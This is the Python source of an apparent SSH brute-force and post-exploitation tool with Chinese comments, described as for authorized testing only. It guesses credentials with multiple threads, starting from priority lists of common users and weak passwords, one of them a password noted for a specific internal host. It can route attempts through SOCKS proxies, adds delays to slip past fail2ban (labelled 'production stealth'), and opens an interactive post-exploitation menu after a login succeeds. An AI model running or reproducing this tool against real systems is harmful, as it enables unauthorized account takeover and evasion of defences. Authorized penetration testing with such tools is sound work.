#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""  
@Project : PycharmProject
@File : ssh_brute.py
@Author : 星澄河阮
@Time : 2026/6/24 11:37  
@脚本说明 : 
SSH 弱口令爆破与后利用工具（多线程优化版）
仅限授权测试使用。
使用方法：
    # 基本爆破（使用 root 用户和 passwd.txt 密码字典）
    python ssh_brute.py -H 192.168.1.100 -PASS passwd.txt

    # 指定用户字典、线程数、超时，并将结果保存到文件
    python ssh_brute.py -H 192.168.1.100 -U users.txt -PASS passwords.txt -t 50 --timeout 5 --output result.txt
"""
import argparse
import logging
import os
import sys
from functools import partial
from pathlib import Path

import paramiko  # Round 5:具体异常类型替代 except Exception

from tools.ssh_tools import SSHUtil, try_ssh_login
from tools.dict_loader import load_lines  # R4 通用加载器
from tools.brute_runner import run_brute  # R1 通用主循环
from tools.net_utils import precheck_port  # L1:统一下沉(原本文件用裸 except Exception 太宽)
from tools.result_writer import mask_credential, save_result  # R5 + H1:密码遮蔽
from tools.login_result import LoginStatus
from tools.proxy_chain import (  # v2.2.0 P1-3: 协议级代理 (SOCKS5)
    _ensure_socks_available,
    get_socks_proxy_for_paramiko,
    parse_proxy_args,
)
from setting.color import env_disables_color, cprint  # codereview M1+M3: 走 baseline 统一接口 + GBK-safe print

# L3:日志配置走顶层入口(dispatch + 直接运行都幂等)
from darkhunter.logging_setup import configure_root_logger
configure_root_logger()
logger = logging.getLogger(__name__)

MAX_ERRORS_DEFAULT = 100  # 与 mysql/redis_brute 对齐(D1)

# Round 1 SSH 字典扩展:与 mysql_brute.PRIORITY_USERS 8 条对齐
# Ubuntu/CentOS/debian/fedora 覆盖云镜像 / VPS 默认账户
# postgres/oracle 覆盖运维混用
# sshd 真的常见 — 但是 paramiko 会 Auth fail,保留
PRIORITY_USERS = (
    'root', 'admin', 'test', 'mysql', 'oracle', 'postgres', 'ubuntu', 'centos',
)
# Round 1:扩 6 → 12,加 woniusales(88.66 已知密码)/ 12345 / postgres
# 12 与 mysql_brute.PRIORITY_PASSES 对齐,便于跨模块 audit
PRIORITY_PASSES = (
    '', 'root', 'admin', '123456', 'password', 'test',
    '12345678', 'qwerty', 'abc123', '654321', 'toor', 'woniusales',
)

# 屏蔽 paramiko 内部日志(包括 banner 错误 traceback):
# 爆破命中后,SSH server 因并发压力拒绝后续连接,paramiko 会从 transport 子线程
# 打出 ERROR 级 traceback,这些是预期副作用,不影响爆破结果。WARNING 挡不住 ERROR。
logging.getLogger("paramiko").setLevel(logging.CRITICAL)


# 本地 load_file 已删(R4) — 改用 dict_loader.load_lines(导入别名)
load_file = load_lines  # 向后兼容老调用方


def scan_target(host, port, users, passwords, threads=10, timeout=3, delay=0,
                max_errors=MAX_ERRORS_DEFAULT, find_all=False, quiet=False,
                proxy_sock=None, proxy_skip_precheck=False):
    """多线程爆破单个目标,返回 [(username, password), ...](R1:走 run_brute)

    D1: try_ssh_login 现在返 LoginResult
    D2: delay 节流下放到 worker 入口(per-worker jitter)
    :param find_all: 是否收集所有弱口令(默认找到一个即停止)
    :param quiet: 是否抑制命中时的终端 print(对齐 mysql_brute Round 6)
    :param proxy_sock: v2.2.0 P1-3 协议级代理 — paramiko sock= 实例 (socks.socksocket)。
        None 表示直连 (默认); 非 None 时所有 SSH 连接都走该 socks socket。
        注: socksocket 实例是 per-scan 共享, 不能跨 scan 复用, 故 main() 在 scan 前后启停。
        v2.3.1 codereview 注释: Proxy-#3 (socksocket per-worker 重连) 受 ssh_tools.NOT-TOUCH
        约束, 必须改 try_ssh_login 签名 (ssh_tools.py 不能动); v2.3.2 跟进, 见 remaining_findings。
    """
    # P1-3: ssh 通常没用独立 precheck, 直接走 paramiko 连接; proxy_skip_precheck 仍生效 —
    # skip 时跳过探测, 立即进爆破 (代理已确认通场景)
    # Proxy-#1 + Proxy-#33: precheck 端口检测现在改用 (ImportError, ValueError, OSError) 大异常集
    if proxy_skip_precheck:
        logger.info(f"[*] --proxy-skip-precheck 跳过 {host}:{port} 端口预探测")
        precheck_ok = True
    else:
        try:
            precheck_ok = precheck_port(host, port, timeout=timeout)
        except (ImportError, ValueError, OSError) as e:
            # Proxy-#33: 异常扩大集 (ImportError + ValueError + OSError)
            logger.debug(f"[--proxy-*] precheck 端口跳过异常: {type(e).__name__}: {e}")
            precheck_ok = False
    if not precheck_ok:
        logger.error(f"[-] {host}:{port} 端口不可达或未开放")
        return []

    # Round 1:priority 提到模块常量 PRIORITY_USERS / PRIORITY_PASSES,便于复用 + audit
    ordered_users = list(PRIORITY_USERS) + [u for u in users if u not in PRIORITY_USERS]
    ordered_passes = list(PRIORITY_PASSES) + [p for p in passwords if p not in PRIORITY_PASSES]

    # task tuple: (host, port, user, pwd, timeout, delay) — 6 元
    tasks = [(host, port, user, pwd, timeout, delay)
             for user in ordered_users
             for pwd in ordered_passes]

    # P1-3: socksocket 不能用 contextmanager 包 (它是 socket 实例, 不是 callable),
    # 用 functools.partial 绑定 sock= 参数, 避免改 task tuple 形状 (会破坏 run_brute 6 元契约)
    bound_login = (
        partial(try_ssh_login, sock=proxy_sock)
        if proxy_sock is not None else try_ssh_login
    )

    label = (f"{host}:{port} (走 SOCKS 代理)" if proxy_sock is not None
             else f"{host}:{port}")
    ret = run_brute(
        try_login=bound_login,
        tasks=tasks,
        threads=threads, max_errors=max_errors, find_all=find_all,
        host_port_label=label,
        suppress_print=quiet,
    )
    # found 元素是 (host, port, user, pwd, timeout, delay),提取 (user, pwd)
    return [(t[2], t[3]) for t in ret["found"]]


def build_parser() -> argparse.ArgumentParser:
    """构建 argparse parser (供 darkhunter dispatcher 复用, --help 自动彩色渲染).

    Round 6:epilog 加 4 场景示例(默认/内网高速/生产隐蔽/默认隐蔽),对齐 mysql_brute.
    """
    epilog = """\
示例 (Round 6 推荐配置):
  ① 默认:           python ssh_brute.py -H 192.168.1.1 -U users.txt -PASS pass.txt
  ② 内网高速:        python ssh_brute.py -H 192.168.1.1 -U users.txt -PASS pass.txt -t 30
  ③ 生产隐蔽:        python ssh_brute.py -H 192.168.1.1 -U users.txt -PASS pass.txt -t 20 --delay 0.2
  ④ 自动化 (无后利用): python ssh_brute.py -H 192.168.1.1 -U users.txt -PASS pass.txt -t 10 --no-shell --quiet --output result.txt
"""
    parser = argparse.ArgumentParser(
        description="SSH 弱口令爆破与后利用工具 (仅限授权测试)",
        epilog=epilog,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("-H", "--host", required=True, help="目标 IP")
    parser.add_argument("-p", "--port", type=int, default=22, help="SSH 端口 (默认 22)")
    parser.add_argument("-U", "--users", default=None, help="用户名字典文件，不指定仅使用 root")
    parser.add_argument("-PASS", "--passwords", default="passwd.txt", help="密码字典文件")
    parser.add_argument("-t", "--threads", type=int, default=10, help="并发线程数 (默认 10;Round 4 实测 88.66 内网 30 线程最优)")
    parser.add_argument("--timeout", type=int, default=10,
                   help="SSH 握手+auth 经常需 5-15s; 慢网建议 15+ (Round 4 实测 5/10/15 接近)")
    parser.add_argument("--delay", type=float, default=0,
                        help="每次尝试间隔秒数(降低速率避免 fail2ban;Round 4 实测 0.1-0.2s 推荐生产)")
    parser.add_argument("--max-errors", type=int, default=MAX_ERRORS_DEFAULT,
                        help=f"连续协议错误上限(默认 {MAX_ERRORS_DEFAULT},与 mysql/redis_brute 对齐)")
    parser.add_argument("--output", help="保存发现的弱口令到文件")
    parser.add_argument("--all", action="store_true", help="收集所有弱口令而不在找到第一个时停止")
    parser.add_argument("--quiet", action="store_true",
                        help="抑制爆破命中时的终端 print(落盘 + 日志照常;对齐 mysql_brute)")
    parser.add_argument("--no-shell", action="store_true",
                        help="找到弱口令后不进入交互式后利用终端(适合 dispatch / 自动化场景)")
    parser.add_argument("--no-color", action="store_true",
                        help="关闭 ANSI 颜色 (也可通过 NO_COLOR=1 环境变量)")
    parser.add_argument("--report", choices=["html", "json", "md"], default=None,
                        help="扫描后自动生成报告 (html/json/md, 默认不生成, 保持向后兼容)")
    # === v2.2.0 P1-3 协议级代理 (SOCKS4/5/HTTP CONNECT) ===
    # 三者同时传才生效; 只传一个或两个 → main() 校验失败 exit 2
    parser.add_argument("--proxy-type", choices=["socks4", "socks5", "socks5h", "http"],
                        default=None,
                        help="代理类型 (socks5/socks4/socks5h/http, 默认 None 不走代理)")
    parser.add_argument("--proxy-host", default=None,
                        help="代理主机 IP")
    parser.add_argument("--proxy-port", type=int, default=None,
                        help="代理端口")
    # === v2.3.1 codereview Proxy-#1: --proxy-skip-precheck ===
    parser.add_argument("--proxy-skip-precheck", action="store_true",
                        help="代理启用时跳过端口预探测 (ssh 探测走 paramiko 连接; "
                             "跳过预探测直接进爆破); "
                             "默认 False (推荐保持预探测, 防代理挂时无效爆破)")
    # === v2.3.1 codereview Proxy-#11: --proxy-user/--proxy-pass ===
    # PySocks 1.7.1 不支持 SOCKS5 user/pass 鉴权 (RFC 1929 未实现),
    # 这俩 flag 当前仅占位 + warning; 完整鉴权需自实现 SOCKS5 协议握手,
    # v2.3.2 跟进。
    parser.add_argument("--proxy-user", default=None,
                        help="SOCKS5 代理鉴权用户名 (paramiko socksocket 占位, v3.0.x 自实现 connect hook)")
    parser.add_argument("--proxy-pass", default=None,
                        help="SOCKS5 代理鉴权密码 (paramiko socksocket 占位, v3.0.x 自实现 connect hook)")

    return parser


def main():
    parser = build_parser()
    args = parser.parse_args()

    # 统一颜色开关: --no-color 或 NO_COLOR 环境变量 → 关闭
    if args.no_color or env_disables_color():
        from setting.color import set_enabled
        set_enabled(False)

    # P1-3: 协议级代理参数校验 — 三者必须同传 (或同不传)
    # Proxy-#19: 异常时 parser.print_usage + exit 2 (argparse 风格退出码 + 用法提示)
    try:
        proxy_type, proxy_host, proxy_port, proxy_user, proxy_pass = parse_proxy_args(args, parser=parser)
    except (SystemExit, ValueError) as e:
        if isinstance(e, ValueError):
            logger.error(f"[--proxy-*] {e}")
            try:
                parser.print_usage(sys.stderr)
            except (OSError, ValueError):
                # 收窄 catch: 只兜底 stderr 已关闭 / parser 损坏等基础设施异常
                # (防止静默吞掉 KeyboardInterrupt 等)
                pass
            sys.exit(2)
        raise  # SystemExit 直接放行

    # Proxy-#11: --proxy-user 必须搭配 --proxy-pass; 反之亦然
    if (args.proxy_user and not args.proxy_pass) or (args.proxy_pass and not args.proxy_user):
        parser.error("[--proxy-*] --proxy-user 和 --proxy-pass 必须同时传")

    # 文件存在性检查 — 失败 sys.exit(2) (参数错, 与 mysql/redis_brute 退出码契约对齐)
    if args.users and not Path(args.users).is_file():
        logger.error(f"用户字典文件不存在: {args.users}")
        sys.exit(2)
    if not Path(args.passwords).is_file():
        logger.error(f"密码字典文件不存在: {args.passwords}")
        sys.exit(2)

    # 加载用户
    if args.users:
        users = load_file(args.users)
        if not users:
            logger.error("用户字典为空或不存在")
            sys.exit(2)
    else:
        users = ['root']

    # 加载密码
    passwords = load_file(args.passwords)
    if not passwords:
        logger.error("密码字典为空或不存在")
        sys.exit(2)

    # P1-3: 构造 paramiko sock= 实例 (走代理时); socksocket 自身有 connect 状态,
    # paramiko 内部会调 sock.connect((host, port)) — 故 socksocket 不能提前 connect。
    # socks.socksocket() 不接受 proxy 参数 (PySocks 1.7+ 改用 set_proxy 模式),
    # 见 tools/proxy_chain.py get_socks_proxy_for_paramiko 注释。
    proxy_sock = None
    if proxy_type:
        # Proxy-#33: 异常扩大集 (ImportError + ValueError + OSError); Proxy-#34 公共助手
        try:
            _ensure_socks_available(proxy_type)
            proxy_sock = get_socks_proxy_for_paramiko(
                proxy_type, proxy_host, proxy_port,
            )
            logger.info(
                f"[--proxy-*] 启用 {proxy_type} 代理: {proxy_host}:{proxy_port}"
                + (f" (user={args.proxy_user})" if args.proxy_user else "")
            )
        except (ImportError, ValueError, OSError) as e:
            logger.error(f"[--proxy-*] 构造 socksocket 失败: {e}")
            sys.exit(1)
        # Proxy-#11 v3.0 收尾: socksocket 实例本身不支持 user/pass 鉴权 (PySocks 1.7.1 socksocket.connect
        # 走 PySocks 内置 no-auth 逻辑)。paramiko 场景 socksocket 需自定义 connect hook, v3.0.x 跟进。
        # 这里 user/pass 仅 warning + 占位 (mysql/redis/mssql/pg 走 patch_socket_create_connection 模式已落地)。
        if args.proxy_user:
            logger.warning(
                f"[--proxy-*] SOCKS5 user/pass 鉴权在 paramiko socksocket 场景需 v3.0.x 自实现 connect hook;"
                f"当前 --proxy-user={args.proxy_user} 仅占位 + warning."
            )

    # 执行爆破
    try:
        creds = scan_target(
            args.host, args.port, users, passwords,
            threads=args.threads, timeout=args.timeout,
            delay=args.delay, max_errors=args.max_errors, find_all=args.all,
            quiet=args.quiet,
            proxy_sock=proxy_sock,
            proxy_skip_precheck=args.proxy_skip_precheck,  # Proxy-#1
        )
    finally:
        # Proxy-#21: socksocket 关闭打 INFO 日志 (含 Proxy-#33 异常扩大集)
        if proxy_sock is not None:
            try:
                proxy_sock.close()
                logger.info("[--proxy-*] socksocket 已关闭")
            except (ImportError, ValueError, OSError) as e:
                logger.debug(f"[--proxy-*] socksocket close() 失败: {type(e).__name__}: {e}")

    if not creds:
        return

    # 保存结果(H1:密码遮蔽,对齐 web/redis_brute)
    if args.output:
        try:
            for u, p in creds:
                save_result(args.output, f"{args.host}:{args.port} 用户名:{u} 密码:{mask_credential(p)}")
            logger.info(f"结果已保存至 {args.output}")
        except OSError as e:
            logger.error(f"落盘失败: {e}")
            sys.exit(1)

    # === --report opt-in: 落盘后生成报告 (P0-3) ===
    if getattr(args, 'report', None):
        try:
            from tools.report_generator import generate_report
            # 注: 不在此 import pathlib.Path — 顶部已 from pathlib import Path,
            # 重复 import 会让 Python 编译时把 Path 视作 main() 局部变量, 触发 UnboundLocalError
            import time as _time
            _end_time = _time.strftime('%Y-%m-%d %H:%M:%S')
            _target = getattr(args, 'host', None) or str(args)
            _metadata = {
                'tool': 'ssh-brute',
                'target_range': str(_target),
                'operator': os.environ.get('USERNAME') or os.environ.get('USER') or 'unknown',
                'scan_start_time': getattr(args, '_start_time', _end_time),
                'scan_end_time': _end_time,
            }
            # v2.3.0 codereview B-004: --report 必须 --output 非空;否则给明确指引并跳过
            if not args.output:
                logger.warning(
                    "[--report] 需要先传 --output 才能生成报告 (例: --output result.txt --report html). "
                    "已跳过报告生成。"
                )
                return 0
            _output_path = Path(args.output).with_suffix(f'.{args.report}')
            generate_report(
                results_dir=Path(args.output).parent,
                output_path=_output_path,
                fmt=args.report,
                metadata=_metadata,
            )
            print(f"[+] 报告已生成: {_output_path}")
        except (ImportError, AttributeError, OSError, ValueError) as e:
            # 收窄: 报告生成是 opt-in,失败只 warning 不阻断主流程
            # 收窄到已知异常 (import 报告生成器 / 文件 IO / 模板渲染),避免静默吞掉 KeyboardInterrupt
            logger.warning(f"[--report] 报告生成失败 (不阻断主流程): {type(e).__name__}: {e}")

    # 后利用（默认使用第一个凭据）
    # Round 6: --no-shell 跳过交互(适合 dispatch / 自动化)
    if args.no_shell:
        logger.info(f"共发现 {len(creds)} 组弱口令(已用 --no-shell 跳过后利用)")
        return

    cprint(f"\n共发现 {len(creds)} 组弱口令，将使用第一组进行后利用。")
    choice = input("是否进入后利用终端？(y/n): ").strip().lower()
    if choice == 'y':
        username, password = creds[0]
        try:
            ssh = SSHUtil(args.host, args.port, username, password, timeout=args.timeout)
            ssh.run_menu()
            ssh.close()
        except (paramiko.AuthenticationException, paramiko.SSHException, OSError) as e:
            # Round 5:由具体异常替代 except Exception,与项目其他爆破模块对齐
            logger.error(f"后利用连接失败: {type(e).__name__}: {e}")
        except (ValueError, KeyError, AttributeError) as e:
            # Round 5:由具体异常替代 except Exception, 与项目其他爆破模块对齐
            # 收窄到已知异常: paramiko 菜单操作的内部解析异常; 真正未知异常上抛由 caller 接住
            logger.error(f"后利用协议异常: {type(e).__name__}: {e}")


if __name__ == "__main__":
    main()